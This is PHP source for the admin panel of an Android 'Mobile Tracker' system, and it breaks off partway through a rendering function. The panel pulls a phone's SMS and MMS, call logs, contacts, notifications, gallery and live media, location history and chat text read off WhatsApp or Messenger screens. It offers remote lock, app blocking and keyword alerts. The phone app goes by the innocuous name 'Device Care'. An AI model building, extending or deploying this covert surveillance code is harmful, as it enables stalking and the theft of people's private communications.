<?php
require_once dirname(__DIR__) . '/bootstrap.php';
requireAdmin();

$page_title   = 'Mobile Tracker';
$current_page = 'mobile_tracker.php';

$db   = new Database();
$conn = $db->getConnection();
tracker_ensure_tables($conn);

$deviceId = (int) ($_GET['id'] ?? 0);

// Flash message stored in session across redirects.
$flash = $_SESSION['tracker_flash'] ?? null;
unset($_SESSION['tracker_flash']);
$message = is_array($flash) ? (string) ($flash['msg'] ?? '') : '';
$error   = is_array($flash) && ($flash['type'] ?? '') === 'error' ? $message : '';
if (is_array($flash) && ($flash['type'] ?? '') !== 'error') {
    $error = '';
} elseif (is_array($flash)) {
    $message = '';
}

// Handle simple POST actions (PRG pattern).
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $action = (string) ($_POST['action'] ?? '');
    try {
        if ($action === 'regenerate_key') {
            $newKey = tracker_generate_enroll_key($conn);
            $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'New enrollment key generated: ' . $newKey . ' — rebuild the APK locally with this key and upload it.'];
        } elseif ($action === 'save_enroll_key') {
            $key = trim((string) ($_POST['enroll_key'] ?? ''));
            if (! preg_match('/^[A-Za-z0-9\-_]{8,64}$/', $key)) {
                $_SESSION['tracker_flash'] = ['type' => 'error', 'msg' => 'Enrollment key must be 8-64 characters (letters, numbers, - or _).'];
            } else {
                tracker_save_setting($conn, 'tracker_enroll_key', $key);
                $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'Enrollment key saved. Rebuild the APK locally with the new key and upload it.'];
            }
        } elseif ($action === 'update_device' && $deviceId > 0) {
            $name   = mb_substr(trim((string) ($_POST['name'] ?? '')), 0, 120);
            $notes  = mb_substr(trim((string) ($_POST['notes'] ?? '')), 0, 2000);
            $status = (string) ($_POST['status'] ?? 'active');
            $status = in_array($status, ['active', 'disabled'], true) ? $status : 'active';
            if ($name === '') {
                $name = 'Android Device';
            }
            $stmt = $conn->prepare('UPDATE tracker_devices SET name = ?, notes = ?, status = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?');
            $stmt->execute([$name, $notes, $status, $deviceId]);
            $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'Device details updated.'];
        } elseif ($action === 'clear_locations' && $deviceId > 0) {
            $stmt = $conn->prepare('DELETE FROM tracker_locations WHERE device_id = ?');
            $stmt->execute([$deviceId]);
            $upd = $conn->prepare('UPDATE tracker_devices SET last_lat = NULL, last_lng = NULL, last_accuracy = NULL, last_location_at = NULL WHERE id = ?');
            $upd->execute([$deviceId]);
            $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'Location history cleared.'];
        } elseif ($action === 'delete_device' && $deviceId > 0) {
            $del = $conn->prepare('DELETE FROM tracker_devices WHERE id = ?');
            $del->execute([$deviceId]);
            $dir = rtrim(FCPATH, '/\\') . DIRECTORY_SEPARATOR . 'uploads' . DIRECTORY_SEPARATOR . 'tracker' . DIRECTORY_SEPARATOR . $deviceId;
            if (is_dir($dir)) {
                foreach (glob($dir . DIRECTORY_SEPARATOR . '*') ?: [] as $f) {
                    if (is_file($f)) {
                        @unlink($f);
                    }
                }
                @rmdir($dir);
            }
            $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'Device deleted.'];
            header('Location: mobile_tracker.php');
            exit;
        } elseif ($action === 'add_schedule' && $deviceId > 0) {
            $label     = mb_substr(trim((string) ($_POST['label'] ?? '')), 0, 120) ?: 'Restriction Rule';
            $schedAct  = (string) ($_POST['sched_action'] ?? 'lock');
            $schedAct  = in_array($schedAct, ['lock', 'ring', 'vibrate'], true) ? $schedAct : 'lock';
            $startTime = trim((string) ($_POST['start_time'] ?? '22:00'));
            $endTime   = trim((string) ($_POST['end_time'] ?? '06:00'));
            $daysArr   = array_values(array_intersect(array_map('strval', (array) ($_POST['days'] ?? [])), ['1','2','3','4','5','6','7']));
            $daysStr   = $daysArr ? implode(',', $daysArr) : '1,2,3,4,5,6,7';
            if (! preg_match('/^\d{2}:\d{2}$/', $startTime) || ! preg_match('/^\d{2}:\d{2}$/', $endTime)) {
                $_SESSION['tracker_flash'] = ['type' => 'error', 'msg' => 'Start and end times must be in HH:MM format.'];
            } else {
                $conn->prepare('INSERT INTO tracker_schedules (device_id, label, action, days, start_time, end_time, enabled) VALUES (?, ?, ?, ?, ?, ?, 1)')
                    ->execute([$deviceId, $label, $schedAct, $daysStr, $startTime, $endTime]);
                tracker_log_event($conn, $deviceId, 'schedule_added', 'Added schedule "' . $label . '" (' . $startTime . '-' . $endTime . ' ' . strtoupper($schedAct) . ')');
                $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'Schedule restriction added.'];
            }
        } elseif ($action === 'toggle_schedule' && $deviceId > 0) {
            $sid = (int) ($_POST['schedule_id'] ?? 0);
            if ($sid > 0) {
                $conn->prepare('UPDATE tracker_schedules SET enabled = IF(enabled = 1, 0, 1) WHERE id = ? AND device_id = ?')->execute([$sid, $deviceId]);
                $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'Schedule status updated.'];
            }
        } elseif ($action === 'delete_schedule' && $deviceId > 0) {
            $sid = (int) ($_POST['schedule_id'] ?? 0);
            if ($sid > 0) {
                $conn->prepare('DELETE FROM tracker_schedules WHERE id = ? AND device_id = ?')->execute([$sid, $deviceId]);
                $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'Schedule deleted.'];
            }
        } elseif ($action === 'add_geofence' && $deviceId > 0) {
            $label    = mb_substr(trim((string) ($_POST['label'] ?? '')), 0, 120) ?: 'Zone';
            $lat      = is_numeric($_POST['lat'] ?? null) ? (float) $_POST['lat'] : null;
            $lng      = is_numeric($_POST['lng'] ?? null) ? (float) $_POST['lng'] : null;
            $radius   = max(25, min(50000, (int) ($_POST['radius_m'] ?? 200)));
            $zoneType = strtolower(trim((string) ($_POST['zone_type'] ?? 'safe')));
            $zoneType = in_array($zoneType, ['safe', 'danger'], true) ? $zoneType : 'safe';
            $onEnter  = ! empty($_POST['alert_on_enter']) ? 1 : 0;
            $onExit   = ! empty($_POST['alert_on_exit']) ? 1 : 0;
            $geoAct   = strtolower(trim((string) ($_POST['geo_action'] ?? 'none')));
            $geoAct   = in_array($geoAct, ['none', 'lock', 'ring', 'vibrate'], true) ? $geoAct : 'none';
            if ($lat === null || $lng === null || $lat < -90 || $lat > 90 || $lng < -180 || $lng > 180) {
                $_SESSION['tracker_flash'] = ['type' => 'error', 'msg' => 'Valid latitude and longitude are required.'];
            } elseif (! $onEnter && ! $onExit) {
                $_SESSION['tracker_flash'] = ['type' => 'error', 'msg' => 'Select at least Enter or Exit alert.'];
            } else {
                $conn->prepare('INSERT INTO tracker_geofences (device_id, label, lat, lng, radius_m, zone_type, alert_on_enter, alert_on_exit, action, enabled) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, 1)')
                    ->execute([$deviceId, $label, $lat, $lng, $radius, $zoneType, $onEnter, $onExit, $geoAct]);
                tracker_log_event($conn, $deviceId, 'geofence_added', 'Added geofence "' . $label . '" (' . strtoupper($zoneType) . ', ' . $radius . 'm)');
                $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'Geofence zone added.'];
            }
        } elseif ($action === 'toggle_geofence' && $deviceId > 0) {
            $gid = (int) ($_POST['geofence_id'] ?? 0);
            if ($gid > 0) {
                $conn->prepare('UPDATE tracker_geofences SET enabled = IF(enabled = 1, 0, 1) WHERE id = ? AND device_id = ?')->execute([$gid, $deviceId]);
                $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'Geofence status updated.'];
            }
        } elseif ($action === 'delete_geofence' && $deviceId > 0) {
            $gid = (int) ($_POST['geofence_id'] ?? 0);
            if ($gid > 0) {
                $conn->prepare('DELETE FROM tracker_geofences WHERE id = ? AND device_id = ?')->execute([$gid, $deviceId]);
                $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'Geofence zone deleted.'];
            }
        } elseif ($action === 'send_lost_message' && $deviceId > 0) {
            $title   = mb_substr(trim((string) ($_POST['lost_title'] ?? '')), 0, 80) ?: 'Lost Phone Notice';
            $message = mb_substr(trim((string) ($_POST['lost_message'] ?? '')), 0, 400);
            $phone   = mb_substr(trim((string) ($_POST['lost_phone'] ?? '')), 0, 32);
            $lock    = ! empty($_POST['lost_lock']);
            if ($message === '') {
                $message = 'This phone is lost. Please contact the owner to return it.';
            }
            tracker_issue_command($conn, $deviceId, 'lost_message', [
                'title'   => $title,
                'message' => $message,
                'phone'   => $phone,
                'lock'    => $lock,
            ], 'admin');
            tracker_log_event($conn, $deviceId, 'command_queued', 'lost_message queued' . ($lock ? ' (with lock)' : ''));
            $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'Lost Mode message sent to device.'];
        } elseif ($action === 'send_tts' && $deviceId > 0) {
            $text   = mb_substr(trim((string) ($_POST['tts_text'] ?? '')), 0, 500);
            $maxVol = ! empty($_POST['tts_max_vol']);
            if ($text === '') {
                $_SESSION['tracker_flash'] = ['type' => 'error', 'msg' => 'Enter text for the device to speak.'];
            } else {
                tracker_issue_command($conn, $deviceId, 'speak_tts', [
                    'text'       => $text,
                    'max_volume' => $maxVol,
                ], 'admin');
                tracker_log_event($conn, $deviceId, 'command_queued', 'speak_tts queued');
                $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'TTS voice message sent to device.'];
            }
        } elseif ($action === 'save_app_rules' && $deviceId > 0) {
            $saved = tracker_save_app_rules($conn, $deviceId, [
                'enabled'             => ! empty($_POST['app_rules_enabled']),
                'blocked_packages'    => (string) ($_POST['blocked_packages'] ?? ''),
                'daily_limit_minutes' => (int) ($_POST['daily_limit_minutes'] ?? 0),
                'limit_action'        => (string) ($_POST['limit_action'] ?? 'home'),
            ]);
            tracker_log_event($conn, $deviceId, 'app_rules_updated', 'App rules updated (' . count($saved['blocked_packages']) . ' blocked, limit ' . $saved['daily_limit_minutes'] . 'm)');
            $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'App blocking & screen-time rules saved.'];
        } elseif ($action === 'save_alert_config' && $deviceId > 0) {
            $savedAlerts = tracker_save_alert_config($conn, $deviceId, [
                'sim_alert_enabled' => ! empty($_POST['sim_alert_enabled']),
                'keywords'          => (string) ($_POST['alert_keywords'] ?? ''),
            ]);
            tracker_log_event($conn, $deviceId, 'alerts_updated', 'Alert config updated (' . count($savedAlerts['keywords']) . ' keywords)');
            $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'SIM change & keyword alerts saved.'];
        } elseif ($action === 'save_sms_cmds' && $deviceId > 0) {
            tracker_save_sms_cmd_config($conn, $deviceId, [
                'enabled'         => ! empty($_POST['sms_cmd_enabled']),
                'pin'             => (string) ($_POST['sms_cmd_pin'] ?? ''),
                'allowed_numbers' => (string) ($_POST['sms_cmd_allowed'] ?? ''),
                'reply_sms'       => ! empty($_POST['sms_cmd_reply']),
            ]);
            tracker_log_event($conn, $deviceId, 'sms_cmd_config', 'Updated SMS command settings');
            $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'SMS command settings saved.'];
        } elseif ($action === 'run_sms_cmd' && $deviceId > 0) {
            $sender = trim((string) ($_POST['sms_sender'] ?? 'admin'));
            $body   = trim((string) ($_POST['sms_body'] ?? ''));
            $res    = tracker_process_sms_command($conn, $deviceId, $sender, $body);
            $_SESSION['tracker_flash'] = ['type' => $res['ok'] ? 'success' : 'error', 'msg' => $res['message']];
        } elseif ($action === 'save_call_sync_interval' && $deviceId > 0) {
            $mins = tracker_save_call_log_sync_interval($conn, $deviceId, (int) ($_POST['call_sync_minutes'] ?? 0));
            tracker_log_event($conn, $deviceId, 'call_sync_interval', $mins > 0 ? 'Auto call log sync set to every ' . $mins . ' min' : 'Auto call log sync set to manual');
            $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => $mins > 0 ? 'Auto call log sync set to every ' . $mins . ' minutes.' : 'Auto call log sync set to manual.'];
        } elseif ($action === 'export_call_logs' && $deviceId > 0) {
            $snaps = tracker_get_snapshots($conn, $deviceId);
            $items = is_array($snaps['call_log']['data']['items'] ?? null) ? $snaps['call_log']['data']['items'] : [];
            while (ob_get_level() > 0) {
                @ob_end_clean();
            }
            $csvName = 'device-' . $deviceId . '-call-logs-' . date('Ymd-His') . '.csv';
            header('Content-Type: text/csv; charset=utf-8');
            header('Content-Disposition: attachment; filename="' . $csvName . '"');
            header('Cache-Control: no-store');
            $out = fopen('php://output', 'w');
            if ($out) {
                fputcsv($out, ['Name', 'Number', 'Type', 'Duration (sec)', 'Duration', 'Date']);
                foreach ($items as $it) {
                    $sec = max(0, (int) ($it['duration'] ?? 0));
                    $dur = $sec > 0 ? (intdiv($sec, 60) > 0 ? intdiv($sec, 60) . 'm ' : '') . ($sec % 60) . 's' : '0s';
                    $ms  = (int) ($it['date'] ?? 0);
                    if ($ms > 0 && $ms < 100000000000) {
                        $ms *= 1000;
                    }
                    $dt = $ms > 0 ? date('Y-m-d H:i:s', (int) floor($ms / 1000)) : '';
                    fputcsv($out, [
                        (string) ($it['name'] ?? ''),
                        (string) ($it['number'] ?? ''),
                        ucfirst((string) ($it['type'] ?? 'call')),
                        $sec,
                        $dur,
                        $dt,
                    ]);
                }
                fclose($out);
            }
            exit;
        } elseif ($action === 'toggle_gallery_pause' && $deviceId > 0) {
            $paused = ! tracker_gallery_sync_paused($conn, $deviceId);
            tracker_set_gallery_sync_paused($conn, $deviceId, $paused);
            tracker_issue_command($conn, $deviceId, $paused ? 'gallery_pause' : 'gallery_resume', [], 'admin');
            tracker_log_event($conn, $deviceId, $paused ? 'gallery_paused' : 'gallery_resumed', $paused ? 'Gallery sync paused by admin' : 'Gallery sync resumed by admin');
            $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => $paused ? 'Gallery sync paused.' : 'Gallery sync resumed.'];
        } elseif ($action === 'delete_selected_media' && $deviceId > 0) {
            $idsRaw = (string) ($_POST['media_ids'] ?? '');
            $ids    = array_values(array_unique(array_filter(array_map('intval', explode(',', $idsRaw)), static fn ($v) => $v > 0)));
            if (! $ids) {
                $_SESSION['tracker_flash'] = ['type' => 'error', 'msg' => 'Select at least one gallery item to delete.'];
            } else {
                $in   = implode(',', array_fill(0, count($ids), '?'));
                $stmt = $conn->prepare("SELECT id, file_path FROM tracker_media WHERE device_id = ? AND id IN ($in)");
                $stmt->execute(array_merge([$deviceId], $ids));
                $rows = $stmt->fetchAll() ?: [];

                $baseRoot = realpath(rtrim(FCPATH, '/\\') . DIRECTORY_SEPARATOR . 'uploads' . DIRECTORY_SEPARATOR . 'tracker');
                $delIds   = [];
                foreach ($rows as $row) {
                    $rel  = ltrim((string) ($row['file_path'] ?? ''), '/\\');
                    $full = realpath(rtrim(FCPATH, '/\\') . DIRECTORY_SEPARATOR . str_replace(['/', '\\'], DIRECTORY_SEPARATOR, $rel));
                    if ($full && $baseRoot && str_starts_with($full, $baseRoot . DIRECTORY_SEPARATOR) && is_file($full)) {
                        @unlink($full);
                    }
                    $delIds[] = (int) $row['id'];
                }
                if ($delIds) {
                    $delIn = implode(',', array_fill(0, count($delIds), '?'));
                    $conn->prepare("DELETE FROM tracker_media WHERE device_id = ? AND id IN ($delIn)")
                        ->execute(array_merge([$deviceId], $delIds));
                }
                tracker_log_event($conn, $deviceId, 'media_bulk_deleted', 'Deleted ' . count($delIds) . ' selected media item(s)');
                $_SESSION['tracker_flash'] = ['type' => 'success', 'msg' => 'Deleted ' . count($delIds) . ' selected item(s).'];
            }
        } elseif ($action === 'download_selected_media' && $deviceId > 0) {
            $idsRaw = (string) ($_POST['media_ids'] ?? '');
            $ids    = array_values(array_unique(array_filter(array_map('intval', explode(',', $idsRaw)), static fn ($v) => $v > 0)));
            if (! $ids) {
                $_SESSION['tracker_flash'] = ['type' => 'error', 'msg' => 'Select at least one gallery item to download.'];
            } elseif (! class_exists('ZipArchive')) {
                $_SESSION['tracker_flash'] = ['type' => 'error', 'msg' => 'ZIP export is not available on this server.'];
            } else {
                $in   = implode(',', array_fill(0, count($ids), '?'));
                $stmt = $conn->prepare("SELECT id, media_type, file_path FROM tracker_media WHERE device_id = ? AND id IN ($in)");
                $stmt->execute(array_merge([$deviceId], $ids));
                $rows = $stmt->fetchAll() ?: [];

                $baseRoot = realpath(rtrim(FCPATH, '/\\') . DIRECTORY_SEPARATOR . 'uploads' . DIRECTORY_SEPARATOR . 'tracker');
                $tmpZip   = tempnam(sys_get_temp_dir(), 'trk_media_');
                $zip      = new ZipArchive();
                $added    = 0;
                if ($tmpZip && $zip->open($tmpZip, ZipArchive::OVERWRITE) === true) {
                    foreach ($rows as $row) {
                        $rel  = ltrim((string) ($row['file_path'] ?? ''), '/\\');
                        $full = realpath(rtrim(FCPATH, '/\\') . DIRECTORY_SEPARATOR . str_replace(['/', '\\'], DIRECTORY_SEPARATOR, $rel));
                        if ($full && $baseRoot && str_starts_with($full, $baseRoot . DIRECTORY_SEPARATOR) && is_file($full)) {
                            $ext  = pathinfo($full, PATHINFO_EXTENSION) ?: 'jpg';
                            $name = preg_replace('/[^a-z0-9_\-]/i', '_', (string) $row['media_type']) . '_' . (int) $row['id'] . '.' . $ext;
                            $zip->addFile($full, $name);
                            $added++;
                        }
                    }
                    $zip->close();
                }

                if ($added === 0 || ! $tmpZip || ! is_file($tmpZip)) {
                    if ($tmpZip && is_file($tmpZip)) {
                        @unlink($tmpZip);
                    }
                    $_SESSION['tracker_flash'] = ['type' => 'error', 'msg' => 'No downloadable files found for the selected items.'];
                } else {
                    while (ob_get_level() > 0) {
                        @ob_end_clean();
                    }
                    $zipName = 'device-' . $deviceId . '-gallery-' . date('Ymd-His') . '.zip';
                    header('Content-Type: application/zip');
                    header('Content-Disposition: attachment; filename="' . $zipName . '"');
                    header('Content-Length: ' . filesize($tmpZip));
                    header('Cache-Control: no-store');
                    readfile($tmpZip);
                    @unlink($tmpZip);
                    exit;
                }
            }
        }
    } catch (Throwable $e) {
        $_SESSION['tracker_flash'] = ['type' => 'error', 'msg' => 'Action failed: ' . $e->getMessage()];
    }

    header('Location: mobile_tracker.php' . ($deviceId > 0 ? '?id=' . $deviceId : ''));
    exit;
}

$enrollKey = tracker_enroll_key($conn);
$catalog   = tracker_command_catalog();

$apkPath = rtrim(FCPATH, '/\\') . DIRECTORY_SEPARATOR . 'downloads' . DIRECTORY_SEPARATOR . 'mobile-tracker.apk';
$apkUrl  = SITE_URL . '/downloads/mobile-tracker.apk';
$apkExists = is_file($apkPath);
$apkSize   = $apkExists ? filesize($apkPath) : 0;
$apkMtime  = $apkExists ? date('d M Y, h:i A', (int) filemtime($apkPath)) : '';

$device = null;
if ($deviceId > 0) {
    $stmt = $conn->prepare('SELECT * FROM tracker_devices WHERE id = ? LIMIT 1');
    $stmt->execute([$deviceId]);
    $device = $stmt->fetch() ?: null;
    if (! $device) {
        $_SESSION['tracker_flash'] = ['type' => 'error', 'msg' => 'Device not found.'];
        header('Location: mobile_tracker.php');
        exit;
    }
}

// Data for list view
$devices = [];
$stats   = ['total' => 0, 'online' => 0, 'offline' => 0, 'pending' => 0];
if (! $device) {
    $rows = $conn->query('SELECT * FROM tracker_devices ORDER BY last_seen_at DESC, id DESC')->fetchAll();
    foreach ($rows as $row) {
        $pub = tracker_device_public($row);
        if ($pub['online']) {
            $stats['online']++;
        }
        $devices[] = $pub;
    }
    $stats['total']   = count($devices);
    $stats['offline'] = $stats['total'] - $stats['online'];
    $stats['pending'] = (int) $conn->query("SELECT COUNT(*) FROM tracker_commands WHERE status = 'pending'")->fetchColumn();
}

// Data for manage view
$locations = [];
$mediaList = [];
$commands  = [];
$events    = [];
$devicePub = null;
$liveMedia = null;
$snapshots = [];
$schedules = [];
$geofences = [];
$appRules  = [];
$alertCfg  = [];
$lastSim   = '';
$telemetry = [];
$smsCmdCfg = [];
$callSyncMinutes = 0;
$callSummary = ['total' => 0, 'incoming' => 0, 'outgoing' => 0, 'missed' => 0, 'duration_sec' => 0];
if ($device) {
    $devicePub = tracker_device_public($device);

    $stmt = $conn->prepare('SELECT * FROM tracker_locations WHERE device_id = ? ORDER BY id DESC LIMIT 30');
    $stmt->execute([$deviceId]);
    $locations = $stmt->fetchAll();

    $stmt = $conn->prepare("SELECT * FROM tracker_media WHERE device_id = ? AND media_type <> 'live' ORDER BY id DESC LIMIT 500");
    $stmt->execute([$deviceId]);
    $mediaList = $stmt->fetchAll();

    $stmt = $conn->prepare("SELECT * FROM tracker_media WHERE device_id = ? AND media_type = 'live' ORDER BY id DESC LIMIT 1");
    $stmt->execute([$deviceId]);
    $liveMedia = $stmt->fetch() ?: null;

    $snapshots = tracker_get_snapshots($conn, $deviceId);

    $stmt = $conn->prepare('SELECT * FROM tracker_commands WHERE device_id = ? ORDER BY id DESC LIMIT 30');
    $stmt->execute([$deviceId]);
    $commands = $stmt->fetchAll();

    $stmt = $conn->prepare('SELECT * FROM tracker_events WHERE device_id = ? ORDER BY id DESC LIMIT 15');
    $stmt->execute([$deviceId]);
    $events = $stmt->fetchAll();

    $schedules = tracker_get_schedules($conn, $deviceId);
    $geofences = tracker_get_geofences($conn, $deviceId);
    $appRules  = tracker_get_app_rules($conn, $deviceId);
    $alertCfg  = tracker_get_alert_config($conn, $deviceId);
    $lastSim   = tracker_get_setting($conn, 'tracker_last_sim_' . $deviceId, '');
    $telemetry = tracker_get_telemetry($conn, $deviceId);
    $smsCmdCfg = tracker_get_sms_cmd_config($conn, $deviceId);
    $callSyncMinutes = tracker_call_log_sync_interval($conn, $deviceId);
    $callSummary = tracker_call_log_summary($snapshots['call_log'] ?? null);
    $galleryPaused = tracker_gallery_sync_paused($conn, $deviceId);
}

// ---- Snapshot rendering helpers (Messages / Call Logs / Apps) ----
if (! function_exists('trk_fmt_ms')) {
    function trk_fmt_ms($ms): string
    {
        $ms = (int) $ms;
        if ($ms <= 0) {
            return '—';
        }
        if ($ms < 100000000000) {
            $ms *= 1000;
        }

        return date('d M Y, h:i A', (int) floor($ms / 1000));
    }
}

if (! function_exists('trk_fmt_secs')) {
    function trk_fmt_secs($sec): string
    {
        $sec = (int) $sec;
        if ($sec <= 0) {
            return '—';
        }
        $m = intdiv($sec, 60);
        $s = $sec % 60;

        return ($m > 0 ? $m . 'm ' : '') . $s . 's';
    }
}

if (! function_exists('trk_fmt_ms_dur')) {
    function trk_fmt_ms_dur($ms): string
    {
        $ms = (int) $ms;
        if ($ms <= 0) {
            return '—';
        }
        $sec = intdiv($ms, 1000);
        if ($sec < 60) {
            return $sec . 's';
        }
        $m = intdiv($sec, 60);
        $h = intdiv($m, 60);
        if ($h > 0) {
            return $h . 'h ' . ($m % 60) . 'm';
        }

        return $m . 'm ' . ($sec % 60) . 's';
    }
}

if (! function_exists('trk_render_sms_rows')) {
    function trk_render_sms_rows(?array $snap): string
    {
        $items = is_array($snap['data']['items'] ?? null) ? $snap['data']['items'] : [];
        if (! $items) {
            return '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No messages synced yet. Tap Sync Messages Now in Live Controls.</td></tr>';
        }
        $html = '';
        foreach ($items as $it) {
            $type  = strtolower((string) ($it['type'] ?? ''));
            $badge = $type === 'sent' ? 'sent' : ($type === 'inbox' ? 'completed' : 'neutral');
            $html .= '<tr><td><strong style="color:#fff;">' . htmlspecialchars((string) ($it['address'] ?? '—')) . '</strong></td>'
                . '<td style="white-space:normal; word-break:break-word; max-width:420px;">' . htmlspecialchars((string) ($it['body'] ?? '')) . '</td>'
                . '<td><span class="trk-badge ' . $badge . '">' . htmlspecialchars(ucfirst($type ?: 'message')) . '</span></td>'
                . '<td>' . htmlspecialchars(trk_fmt_ms($it['date'] ?? 0)) . '</td></tr>';
        }

        return $html;
    }
}

if (! function_exists('trk_render_call_rows')) {
    function trk_render_call_rows(?array $snap): string
    {
        $items = is_array($snap['data']['items'] ?? null) ? $snap['data']['items'] : [];
        if (! $items) {
            return '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No call logs synced yet. Tap Sync Call Logs Now in Live Controls.</td></tr>';
        }
        $html = '';
        foreach ($items as $it) {
            $type  = strtolower((string) ($it['type'] ?? ''));
            $badge = $type === 'missed' ? 'failed' : ($type === 'incoming' ? 'completed' : ($type === 'outgoing' ? 'sent' : 'neutral'));
            $num   = (string) ($it['number'] ?? '—');
            $name  = trim((string) ($it['name'] ?? ''));
            $html .= '<tr><td><strong style="color:#fff;">' . htmlspecialchars($name !== '' ? $name : $num) . '</strong>'
                . ($name !== '' && $num !== '' && $name !== $num ? '<div class="trk-sub">' . htmlspecialchars($num) . '</div>' : '')
                . '</td>'
                . '<td><span class="trk-badge ' . $badge . '">' . htmlspecialchars(ucfirst($type ?: 'call')) . '</span></td>'
                . '<td>' . htmlspecialchars(trk_fmt_secs($it['duration'] ?? 0)) . '</td>'
                . '<td>' . htmlspecialchars(trk_fmt_ms($it['date'] ?? 0)) . '</td></tr>';
        }

        return $html;
    }
}

if (! function_exists('trk_render_apps_rows')) {
    function trk_render_apps_rows(?array $snap): string
    {
        $data = is_array($snap['data'] ?? null) ? $snap['data'] : [];
        $apps = is_array($data['apps'] ?? null) ? $data['apps'] : [];
        if (! $apps) {
            return '<tr><td colspan="5" class="trk-muted" style="text-align:center; padding:1.2rem;">No apps synced yet. Tap Sync Apps &amp; Usage in Live Controls.</td></tr>';
        }
        $html = '';
        if (empty($data['usage_access'])) {
            $html .= '<tr><td colspan="5" style="padding:0.7rem 0.75rem;"><div class="trk-alert" style="background:rgba(var(--warning-rgb),0.1); border:1px solid rgba(var(--warning-rgb),0.25); color:var(--warning);"><i class="fas fa-triangle-exclamation"></i> Usage Access is not enabled on the phone — app list is shown but usage time is unavailable. Enable Usage Access in the Device Care app.</div></td></tr>';
        }
        foreach ($apps as $a) {
            $sys = ! empty($a['system']);
            $html .= '<tr><td><strong style="color:#fff;">' . htmlspecialchars((string) ($a['name'] ?? '—')) . '</strong></td>'
                . '<td class="trk-muted" style="font-family:monospace; font-size:0.76rem;">' . htmlspecialchars((string) ($a['package'] ?? '')) . '</td>'
                . '<td>' . htmlspecialchars(trk_fmt_ms_dur($a['foreground_ms'] ?? 0)) . '</td>'
                . '<td>' . htmlspecialchars(trk_fmt_ms($a['last_used'] ?? 0)) . '</td>'
                . '<td>' . ($sys ? '<span class="trk-badge neutral">System</span>' : '<span class="trk-badge online">User</span>') . '</td></tr>';
        }

        return $html;
    }
}

if (! function_exists('trk_render_notif_rows')) {
    function trk_render_notif_rows(?array $snap): string
    {
        $items = is_array($snap['data']['items'] ?? null) ? $snap['data']['items'] : [];
        if (! $items) {
            return '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">Waiting for notifications from the phone...</td></tr>';
        }
        $html = '';
        foreach ($items as $it) {
            $html .= '<tr><td><strong style="color:#fff;">' . htmlspecialchars((string) ($it['app'] ?? 'App')) . '</strong></td>'
                . '<td>' . htmlspecialchars((string) ($it['title'] ?? '')) . '</td>'
                . '<td style="white-space:normal; word-break:break-word; max-width:420px;">' . htmlspecialchars((string) ($it['text'] ?? '')) . '</td>'
                . '<td>' . htmlspecialchars(trk_fmt_ms($it['time'] ?? 0)) . '</td></tr>';
        }

        return $html;
    }
}

if (! function_exists('trk_render_chat_screen')) {
    function trk_render_chat_screen(?array $snap, string $pkg = ''): string
    {
        $data = is_array($snap['data'] ?? null) ? $snap['data'] : [];
        $entry = $data;
        if ($pkg !== '' && is_array($data['apps'][$pkg] ?? null)) {
            $entry = $data['apps'][$pkg];
        }
        $texts = is_array($entry['texts'] ?? null) ? $entry['texts'] : [];
        if (! $texts) {
            return '<div class="trk-empty" style="padding:1.4rem 0.5rem;"><i class="fas fa-comments"></i>Waiting for chat screen text... Open WhatsApp, Messenger or another chat app on the phone.</div>';
        }
        $html = '<div class="trk-sub" style="margin-bottom:0.6rem;">' . htmlspecialchars((string) ($entry['app'] ?? 'Chat')) . ' · ' . htmlspecialchars(trk_fmt_ms($entry['time'] ?? 0)) . '</div>'
            . '<div style="display:flex; flex-direction:column; gap:0.35rem; max-height:420px; overflow-y:auto;">';
        foreach ($texts as $t) {
            $html .= '<div class="trk-chat-line">' . htmlspecialchars((string) $t) . '</div>';
        }

        return $html . '</div>';
    }
}

if (! function_exists('trk_render_mms_rows')) {
    function trk_render_mms_rows(?array $snap): string
    {
        $items = is_array($snap['data']['items'] ?? null) ? $snap['data']['items'] : [];
        if (! $items) {
            return '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No MMS synced yet. Tap Sync MMS Now in Live Controls.</td></tr>';
        }
        $html = '';
        foreach ($items as $it) {
            $body = trim((string) ($it['subject'] ?? ''));
            if ($body !== '') {
                $body .= ' — ';
            }
            $body .= (string) ($it['body'] ?? '');
            $html .= '<tr><td><strong style="color:#fff;">' . htmlspecialchars((string) ($it['address'] ?? '—')) . '</strong></td>'
                . '<td style="white-space:normal; word-break:break-word; max-width:420px;">' . htmlspecialchars($body) . '</td>'
                . '<td><span class="trk-badge neutral">' . htmlspecialchars(ucfirst((string) ($it['type'] ?? 'mms'))) . '</span></td>'
                . '<td>' . htmlspecialchars(trk_fmt_ms($it['date'] ?? 0)) . '</td></tr>';
        }

        return $html;
    }
}

if (! function_exists('trk_render_contacts_rows')) {
    function trk_render_contacts_rows(?array $snap): string
    {
        $items = is_array($snap['data']['items'] ?? null) ? $snap['data']['items'] : [];
        if (! $items) {
            return '<tr><td colspan="3" class="trk-muted" style="text-align:center; padding:1.2rem;">No contacts synced yet. Tap Sync Contacts in Live Controls.</td></tr>';
        }
        $html = '';
        foreach ($items as $it) {
            $html .= '<tr><td><strong style="color:#fff;">' . htmlspecialchars((string) ($it['name'] ?? '—')) . '</strong></td>'
